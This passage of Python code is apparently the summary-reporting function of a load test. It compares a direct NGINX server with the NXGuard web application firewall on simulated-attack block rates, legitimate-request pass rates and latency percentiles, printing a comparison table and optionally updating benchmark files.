    direct_entries = [e for e in all_entries if e.name.startswith("direct:")]
    nxguard_entries = [e for e in all_entries if e.name.startswith("nxguard:")]

    direct = _combine_entries(environment.stats, direct_entries, "direct:all")
    nxguard = _combine_entries(environment.stats, nxguard_entries, "nxguard:all")
    if not direct or not nxguard or direct.num_requests == 0 or nxguard.num_requests == 0:
        print("\n[NXGuard Attack] Insufficient data to compare direct vs nxguard.")
        return

    d_atk_total = _COUNTERS["direct_attack_total"]
    d_atk_blk = _COUNTERS["direct_attack_blocked"]
    n_atk_total = _COUNTERS["nxguard_attack_total"]
    n_atk_blk = _COUNTERS["nxguard_attack_blocked"]
    d_blk_pct = (d_atk_blk / d_atk_total * 100.0) if d_atk_total else 0.0
    n_blk_pct = (n_atk_blk / n_atk_total * 100.0) if n_atk_total else 0.0

    d_legit_total = _COUNTERS["direct_legit_total"]
    d_legit_ok = _COUNTERS["direct_legit_ok"]
    n_legit_total = _COUNTERS["nxguard_legit_total"]
    n_legit_ok = _COUNTERS["nxguard_legit_ok"]
    d_legit_pct = (d_legit_ok / d_legit_total * 100.0) if d_legit_total else 100.0
    n_legit_pct = (n_legit_ok / n_legit_total * 100.0) if n_legit_total else 100.0

    direct_min = direct.min_response_time or 0.0
    nxg_min = nxguard.min_response_time or 0.0
    direct_avg = direct.avg_response_time
    nxg_avg = nxguard.avg_response_time
    direct_p50 = direct.median_response_time
    nxg_p50 = nxguard.median_response_time
    direct_p95 = direct.get_response_time_percentile(0.95)
    nxg_p95 = nxguard.get_response_time_percentile(0.95)
    direct_p99 = direct.get_response_time_percentile(0.99)
    nxg_p99 = nxguard.get_response_time_percentile(0.99)
    direct_max = direct.max_response_time
    nxg_max = nxguard.max_response_time

    metrics = [
        ("Min", direct_min, nxg_min),
        ("Avg", direct_avg, nxg_avg),
        ("Median (p50)", direct_p50, nxg_p50),
        ("p95", direct_p95, nxg_p95),
        ("p99", direct_p99, nxg_p99),
        ("Max", direct_max, nxg_max),
    ]

    print("\n============== NXGuard Attack Load Comparison ==============")
    print(
        f"Direct NGINX : {direct.num_requests} reqs | {direct.total_rps:.2f} req/s | "
        f"Attacks Blocked: {d_atk_blk}/{d_atk_total} ({d_blk_pct:.2f}%) | "
        f"Legit Pass: {d_legit_ok}/{d_legit_total} ({d_legit_pct:.2f}%)"
    )
    print(
        f"NXGuard WAF  : {nxguard.num_requests} reqs | {nxguard.total_rps:.2f} req/s | "
        f"Attacks Blocked: {n_atk_blk}/{n_atk_total} ({n_blk_pct:.2f}%) | "
        f"Legit Pass: {n_legit_ok}/{n_legit_total} ({n_legit_pct:.2f}%)"
    )
    print("-" * 68)
    print(f"{'Metric':<15} {'Direct (ms)':>12} {'NXGuard (ms)':>13} {'Extra (ms)':>12} {'Extra (%)':>11}")
    print("-" * 68)
    for label, d_val, n_val in metrics:
        diff = n_val - d_val
        pct = (diff / d_val * 100.0) if d_val > 0 else 0.0
        print(f"{label:<15} {d_val:>12.2f} {n_val:>13.2f} {diff:>+12.2f} {pct:>+10.1f}%")
    print("============================================================\n")

    if UPDATE_DOCS:
        topo = _detect_compose_topology()
        summary = {
            "users": _resolve_user_count(environment) or 100,
            "duration": _format_duration(environment, [direct, nxguard]),
            "workers": topo["workers"],
            "memory": topo["memory"],
            "cpuset": topo["cpuset"],
            "backend_image": topo["backend_image"],
            "backend_replicas": topo["backend_replicas"],
            "backend_memory": topo["backend_memory"],
            "ipxa_memory": topo["ipxa_memory"],
            "attack_ratio": ATTACK_RATIO,
            "ip_pool_size": IP_POOL_SIZE,
            "direct_reqs": direct.num_requests,
            "nxg_reqs": nxguard.num_requests,
            "total_reqs": direct.num_requests + nxguard.num_requests,
            "direct_rps": direct.total_rps,
            "nxg_rps": nxguard.total_rps,
            "agg_rps": direct.total_rps + nxguard.total_rps,
            "direct_min": direct_min,
            "nxg_min": nxg_min,
            "min_diff": nxg_min - direct_min,
            "direct_avg": direct_avg,
            "nxg_avg": nxg_avg,
            "avg_diff": nxg_avg - direct_avg,
            "direct_p50": direct_p50,
            "nxg_p50": nxg_p50,
            "p50_diff": nxg_p50 - direct_p50,
            "direct_p95": direct_p95,
            "nxg_p95": nxg_p95,
            "p95_diff": nxg_p95 - direct_p95,
            "direct_attack_total": d_atk_total,
            "direct_attack_blocked": d_atk_blk,
            "direct_block_pct": d_blk_pct,
            "nxguard_attack_total": n_atk_total,
            "nxg_attack_total": n_atk_total,
            "nxg_attack_blocked": n_atk_blk,
            "nxg_block_pct": n_blk_pct,
            "direct_legit_total": d_legit_total,
            "direct_legit_ok": d_legit_ok,
            "direct_legit_pass_pct": d_legit_pct,
            "nxg_legit_total": n_legit_total,
            "nxg_legit_ok": n_legit_ok,
            "nxg_legit_pass_pct": n_legit_pct,
        }
        updated_files = _update_attack_artifacts(summary)
        if updated_files:
            print("[NXGuard Attack] Updated benchmark files:", ", ".join(updated_files))
